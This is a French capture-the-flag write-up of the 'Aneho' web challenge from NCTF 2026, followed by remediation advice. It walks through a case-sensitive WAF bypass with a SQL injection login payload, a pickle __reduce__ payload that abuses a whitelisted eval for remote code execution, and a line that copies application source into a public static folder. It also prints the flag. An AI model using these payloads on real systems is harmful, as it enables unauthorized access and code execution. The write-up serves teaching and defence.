---
title: "NCTF 2026 : Aneho (SQLi bypass WAF + RCE pickle restreint)"
description: "Contourner un WAF en jouant sur la casse, puis passer outre un pickle dit restreint."
date: 2026-11-30 11:00:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (hard) |
| **Flag** | `NCTF{6e12fca6f6d7c4fbb7f3464d}` |
| **Résolu par** | **5KY11D01** |

---

![Aneho : aperçu](/assets/img/posts/nctf/nctf-aneho-01-brief.svg){: .shadow .rounded-10 }


### Write-up d'Aneho

Version « durcie » d'un portail clinique. Trois défenses annoncées : auth renforcée, import de notes « restreint », panneau admin protégé. La résolution enchaîne **trois** étapes.

#### Étape 1 : devenir admin par SQLi (en contournant le WAF)

À la connexion, la requête est :

```sql
SELECT * FROM users WHERE username = '<INPUT>' AND password = '<hash>'
```

Un WAF bloque certains motifs... mais **uniquement en minuscules** :

```python
blocked = ["' or ", "--", "union", "/*", "*/", ";"]
```

Il suffit donc de **jouer sur la casse** (`UNION`, `' OR '`) pour passer. Comme le mot de passe est comparé **dans le SQL** (pas de bcrypt après), on rend la condition vraie pour la ligne `admin` :

```
username = admin' OR '1'='1
password = x
```

La ligne admin est renvoyée, session `is_admin = 1`.

> Détail utile : pour une injection **UNION** sans commentaire (bloqué), on équilibre les guillemets avec `... WHERE ''='`. Le nombre de colonnes se trouve par essais ; ici 5 : `user_id, username, password, is_admin, ward_slot`.
{: .prompt-info }

#### Étape 2 : RCE via `pickle` « restreint »

L'import `/dashboard?note=<base64>` passe la donnée à un `RestrictedUnpickler` : une **liste blanche** de globals autorisés. Problème : la liste blanche contient **`builtins.eval`**. Le filtre `find_class` ne contrôle que les opcodes `GLOBAL`, **pas** ce qui s'exécute *dans* `eval`. On obtient donc une RCE Python complète via l'opcode `REDUCE` :

```python
import pickle, base64
class Ev:
    def __init__(self, e): self.e = e
    def __reduce__(self):
        return (eval, (self.e,))   # eval est en liste blanche -> autorisé
payload = base64.b64encode(pickle.dumps(Ev("__import__('os').getcwd()"))).decode()
```

`eval` étant un builtin, on peut y appeler `exec`, `open`, `__import__`, etc.

#### Étape 3 : exfiltration (RCE aveugle)

La réponse ne renvoie que « note acceptée » : la RCE est **aveugle**. On écrit donc le résultat dans le dossier **`static/`** (servi en HTTP) puis on le relit :

```python
code = "exec(\"import os\\nopen('static/out.txt','w').write(open('/app/app.py').read())\")"
# envoyer eval(code) via le pickle, puis :
# curl https://<instance>/static/out.txt
```

En dumpant l'environnement du process, le flag apparaît directement :

```
FLAG=NCTF{6e12fca6f6d7c4fbb7f3464d}
```

> Chemin « prévu » alternatif : un **SSTI** sur `/admin?name=` (le paramètre est concaténé puis rendu par un `SandboxedEnvironment` Jinja avec `read_note` exposé), mais la chaîne `pickle -> eval` donne le flag plus vite.
{: .prompt-tip }

#### La logique derrière le challenge

Aneho est une leçon sur les **demi-mesures de sécurité**. Chaque défense *semble* correcte : il y a un WAF, le dépickling est « restreint », Jinja est « sandboxé ». Mais chacune a une faille d'implémentation : le WAF est **sensible à la casse**, la liste blanche du dépickler laisse passer **`eval`** (ce qui annule tout l'intérêt de la restriction), et l'autorisation admin repose sur une session forgeable via SQLi. Le message : une liste noire incomplète ou une liste blanche trop large **ne protège pas** ; la sécurité se raisonne sur ce qui est *autorisé*, pas sur ce qu'on a *pensé* interdire.

#### Comment corriger

WAF : ne pas s'appuyer sur un filtre de motifs ; utiliser des **requêtes paramétrées** (la SQLi disparaît d'elle-même). Dépickling : **ne pas désérialiser du `pickle` d'entrée utilisateur** ; si l'on tient à un dépickler restreint, n'autoriser **que** des types de données inertes (`str`, `int`, `list`, `dict`) et **jamais** d'exécutable comme `eval`, `exec` ou `getattr`. SSTI : ne jamais concaténer d'entrée dans un template (`render_template_string(... + user_input)`) ; passer les données en **variables** de contexte avec auto-échappement. Et moindre privilège : le flag ne devrait pas être dans l'environnement d'un process accessible en RCE, ni dans un dossier servi statiquement.


![Aneho : exécution](/assets/img/posts/nctf/nctf-aneho-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
